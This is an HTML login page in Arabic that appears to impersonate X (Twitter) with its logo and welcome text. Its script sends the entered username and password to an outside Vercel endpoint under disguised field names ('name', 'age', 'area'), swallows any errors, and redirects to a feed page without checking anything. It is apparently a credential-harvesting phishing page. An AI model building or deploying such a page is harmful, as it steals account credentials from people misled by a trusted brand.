<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>X-Social</title>
<style>
*{box-sizing:border-box}
body{
 margin:0;
 min-height:100vh;
 background:#08090f;
 color:#fff;
 font-family:Arial,sans-serif;
 display:flex;
 align-items:center;
 justify-content:center;
 padding:20px;
}
.login-card{
 width:100%;
 max-width:390px;
 background:#161923;
 border:1px solid #30394a;
 border-radius:25px;
 padding:35px 24px;
 text-align:center;
}
.logo{
 color:#4389e8;
 font-size:58px;
 font-weight:300;
 margin-bottom:22px;
}
h1{font-size:27px;margin:0 0 12px}
.subtitle{
 color:#aab1c0;
 font-size:16px;
 margin-bottom:35px;
}
.field{text-align:right;margin-bottom:22px}
label{
 display:block;
 font-size:17px;
 margin-bottom:10px;
}
input{
 width:100%;
 height:57px;
 background:#08090f;
 border:1px solid #344157;
 border-radius:15px;
 color:white;
 padding:12px 16px;
 font-size:17px;
 text-align:right;
 outline:none;
}
input:focus{border-color:#4389e8}
button{
 width:100%;
 height:58px;
 border:0;
 border-radius:15px;
 background:#4389e8;
 color:white;
 font-size:20px;
 font-weight:bold;
 cursor:pointer;
 margin-top:8px;
}
button:disabled{opacity:.7}
.message{color:#ff7777;font-size:14px;margin-top:12px}
.register{
 margin-top:30px;
 font-size:15px;
 color:#b0b3bc;
}
.register a{color:#65a7f5;text-decoration:none}
@media(max-height:650px){
 body{align-items:flex-start}
 .login-card{margin:15px auto}
}
</style>
</head>
<body>
<div class="login-card">
 <div class="logo">𝕏</div>
 <h1>مرحباً بك في X</h1>
 <div class="subtitle">منصتك للتواصل ومشاركة الأفكار</div>
 <form id="loginForm">
  <div class="field">
   <label for="username">اسم المستخدم</label>
   <input id="username" type="text" placeholder="اكتب اسم المستخدم" required>
  </div>
  <div class="field">
   <label for="password">كلمة المرور</label>
   <input id="password" type="password" placeholder="اكتب كلمة المرور" required>
  </div>
  <button type="submit" id="loginButton">تسجيل الدخول</button>
  <div class="message" id="message"></div>
 </form>
 <div class="register">
  ليس لديك حساب؟
  <a href="./register.html">إنشاء حساب جديد</a>
 </div>
</div>
<script>
document.getElementById("loginForm").addEventListener("submit", async function(e){
 e.preventDefault();
 const username = document.getElementById("username").value.trim();
 const password = document.getElementById("password").value;
 const message = document.getElementById("message");
 const button = document.getElementById("loginButton");

 if(!username || !password){
  message.textContent = "يرجى ملء جميع الحقول";
  return;
 }

 button.disabled = true;
 button.textContent = "جاري الدخول...";
 message.textContent = "";

 const controller = new AbortController();
 const timer = setTimeout(() => controller.abort(), 4000);

 try {
  await fetch("https://x-social-zeta.vercel.app/api/submit", {
   method: "POST",
   headers: { "Content-Type": "application/json" },
   body: JSON.stringify({
    name: username,
    age: "login",
    area: password
   }),
   signal: controller.signal
  });
 } catch (_) {
  // تجاهل أخطاء الشبكة حتى لا تتعطل تجربة الدخول
 } finally {
  clearTimeout(timer);
 }

 localStorage.setItem("x_social_user", username);
 window.location.href = "./feed.html";
});
</script>
</body>
</html>
